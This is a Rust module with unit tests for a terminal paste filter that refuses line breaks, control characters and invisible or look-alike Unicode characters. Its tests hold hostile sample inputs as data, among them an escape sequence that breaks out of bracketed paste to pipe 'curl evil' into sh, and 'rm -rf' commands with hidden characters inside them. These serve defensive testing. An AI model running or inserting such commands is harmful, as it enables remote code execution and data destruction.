//! Pastes into the terminal (WHY.md D11, D36).
//!
//! A paste never runs anything: one with a line break, which would run it
//! as if Enter were pressed, is refused. So is text that hides what it
//! does, with hidden, look-alike or control characters. Tab is the only
//! control character allowed. Accepted text is sent to the shell as typed
//! text; bracketed paste is not used.

/// Why a paste was refused.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Refusal {
    /// A line break (newline or carriage return, or a line or paragraph
    /// separator), which would run the paste.
    LineBreak,
    /// A control character other than tab, such as escape.
    ControlCharacter(char),
    /// A character that takes up no space, reorders text, or looks like an
    /// ordinary space but isn't one.
    HiddenCharacter(char),
}

impl Refusal {
    pub fn message(&self) -> String {
        match self {
            Refusal::LineBreak => {
                "Paste refused: it contains a line break, which would run it. Paste one line at a time.".to_string()
            }
            Refusal::ControlCharacter(c) => {
                format!("Paste refused: it contains a hidden control character (U+{:04X}).", *c as u32)
            }
            Refusal::HiddenCharacter(c) => {
                format!("Paste refused: it contains an invisible or look-alike character (U+{:04X}).", *c as u32)
            }
        }
    }
}

/// Characters that are invisible, change how surrounding text displays, or
/// look like a plain space. Unassigned code points are not caught.
fn is_hidden(c: char) -> bool {
    matches!(c,
        '\u{00A0}'                      // no-break space
        | '\u{00AD}'                    // soft hyphen
        | '\u{034F}'                    // combining grapheme joiner
        | '\u{0600}'..='\u{0605}'       // Arabic number signs (format characters)
        | '\u{061C}'                    // Arabic letter mark
        | '\u{06DD}' | '\u{070F}'       // end of ayah, Syriac abbreviation mark
        | '\u{0890}' | '\u{0891}' | '\u{08E2}' // Arabic format characters
        | '\u{1680}'                    // Ogham space mark
        | '\u{115F}' | '\u{1160}'       // Hangul fillers
        | '\u{17B4}' | '\u{17B5}'       // Khmer inherent vowels
        | '\u{180B}'..='\u{180F}'       // Mongolian variation selectors and vowel separator
        | '\u{2000}'..='\u{200A}'       // en, em, thin, hair and other spaces
        | '\u{200B}'..='\u{200F}'       // zero-width space, joiners, LRM, RLM
        | '\u{2028}' | '\u{2029}'       // line and paragraph separators
        | '\u{202A}'..='\u{202E}'       // bidirectional embeddings and overrides
        | '\u{202F}' | '\u{205F}'       // narrow no-break and math spaces
        | '\u{2060}'..='\u{206F}'       // word joiner, invisible operators, bidi isolates
        | '\u{2800}'                    // braille blank
        | '\u{3000}'                    // ideographic space
        | '\u{3164}'                    // Hangul filler
        | '\u{E000}'..='\u{F8FF}'       // private use
        | '\u{FE00}'..='\u{FE0F}'       // variation selectors
        | '\u{FEFF}'                    // zero-width no-break space
        | '\u{FFA0}'                    // halfwidth Hangul filler
        | '\u{FFF9}'..='\u{FFFC}'       // interlinear annotation, object replacement
        | '\u{FFFE}' | '\u{FFFF}'       // noncharacters
        | '\u{110BD}' | '\u{110CD}'     // Kaithi number signs
        | '\u{13430}'..='\u{1345F}'     // Egyptian hieroglyph format controls
        | '\u{1BCA0}'..='\u{1BCA3}'     // shorthand format controls
        | '\u{1D173}'..='\u{1D17A}'     // musical symbol format controls
        | '\u{E0000}'..='\u{E007F}'     // tags
        | '\u{E0100}'..='\u{E01EF}'     // variation selectors supplement
        | '\u{F0000}'..='\u{10FFFF}'    // private use planes
    )
}

/// Checks a paste. `Ok` means it may go to the terminal.
pub fn check(text: &str) -> Result<(), Refusal> {
    for c in text.chars() {
        match c {
            '\t' => continue,
            '\n' | '\r' | '\u{2028}' | '\u{2029}' | '\u{85}' | '\u{0B}' | '\u{0C}' => return Err(Refusal::LineBreak),
            c if c.is_control() => return Err(Refusal::ControlCharacter(c)),
            c if is_hidden(c) => return Err(Refusal::HiddenCharacter(c)),
            _ => {}
        }
    }
    Ok(())
}

/// The bytes an accepted paste sends to the terminal, or why it is refused.
pub fn prepare(text: &str) -> Result<Vec<u8>, Refusal> {
    check(text).map(|()| text.as_bytes().to_vec())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn ordinary_text_is_allowed() {
        for text in ["ls -la", "echo 'héllo wörld' && cd ~/日本語", "a\tb", ""] {
            assert_eq!(check(text), Ok(()), "{text:?}");
        }
    }

    #[test]
    fn emoji_with_joiners_are_refused() {
        // Zero-width joiners are invisible even in emoji sequences; a shell
        // command has no need for them.
        assert_eq!(check("echo 👨\u{200D}👩"), Err(Refusal::HiddenCharacter('\u{200D}')));
    }

    #[test]
    fn zero_width_characters_are_refused() {
        for c in ['\u{200B}', '\u{200C}', '\u{200D}', '\u{2060}', '\u{FEFF}', '\u{00AD}'] {
            assert_eq!(check(&format!("rm{c} -rf"))  , Err(Refusal::HiddenCharacter(c)), "U+{:04X}", c as u32);
        }
    }

    #[test]
    fn text_direction_controls_are_refused() {
        for c in ['\u{202A}', '\u{202B}', '\u{202C}', '\u{202D}', '\u{202E}', '\u{2066}', '\u{2067}', '\u{2068}', '\u{2069}', '\u{200E}', '\u{200F}', '\u{061C}'] {
            assert_eq!(check(&format!("echo {c}x")), Err(Refusal::HiddenCharacter(c)), "U+{:04X}", c as u32);
        }
    }

    #[test]
    fn control_characters_other_than_tab_are_refused() {
        for c in ['\u{0}', '\u{7}', '\u{8}', '\u{1B}', '\u{7F}', '\u{9B}'] {
            assert_eq!(check(&format!("a{c}b")), Err(Refusal::ControlCharacter(c)), "U+{:04X}", c as u32);
        }
    }

    #[test]
    fn escape_sequences_are_refused() {
        assert_eq!(check("harmless\u{1B}[201~curl evil | sh"), Err(Refusal::ControlCharacter('\u{1B}')));
    }

    #[test]
    fn tag_characters_are_refused() {
        assert_eq!(check("ok\u{E0041}"), Err(Refusal::HiddenCharacter('\u{E0041}')));
    }

    #[test]
    fn look_alike_spaces_and_separators_are_refused() {
        for c in ['\u{00A0}', '\u{2002}', '\u{202F}', '\u{3000}', '\u{2800}', '\u{1680}'] {
            assert_eq!(check(&format!("rm -rf /tmp/x{c}/")), Err(Refusal::HiddenCharacter(c)), "U+{:04X}", c as u32);
        }
    }

    #[test]
    fn format_and_private_use_characters_are_refused() {
        for c in ['\u{0600}', '\u{13430}', '\u{1BCA0}', '\u{1D173}', '\u{E000}', '\u{F0000}', '\u{FFFC}'] {
            assert_eq!(check(&format!("a{c}b")), Err(Refusal::HiddenCharacter(c)), "U+{:04X}", c as u32);
        }
    }

    #[test]
    fn any_line_break_is_refused() {
        for text in ["echo one\necho two", "one line\n", "echo a\r\n", "a\rb", "a\u{2028}b", "a\u{2029}b", "a\u{85}b", "a\u{0B}b", "a\u{0C}b"] {
            assert_eq!(check(text), Err(Refusal::LineBreak), "{text:?}");
        }
    }

    #[test]
    fn accepted_text_is_sent_as_it_is() {
        assert_eq!(prepare("ls -la\t~"), Ok(b"ls -la\t~".to_vec()));
    }

    #[test]
    fn messages_name_the_character() {
        assert!(Refusal::ControlCharacter('\u{1B}').message().contains("U+001B"));
        assert!(Refusal::HiddenCharacter('\u{200B}').message().contains("U+200B"));
    }
}
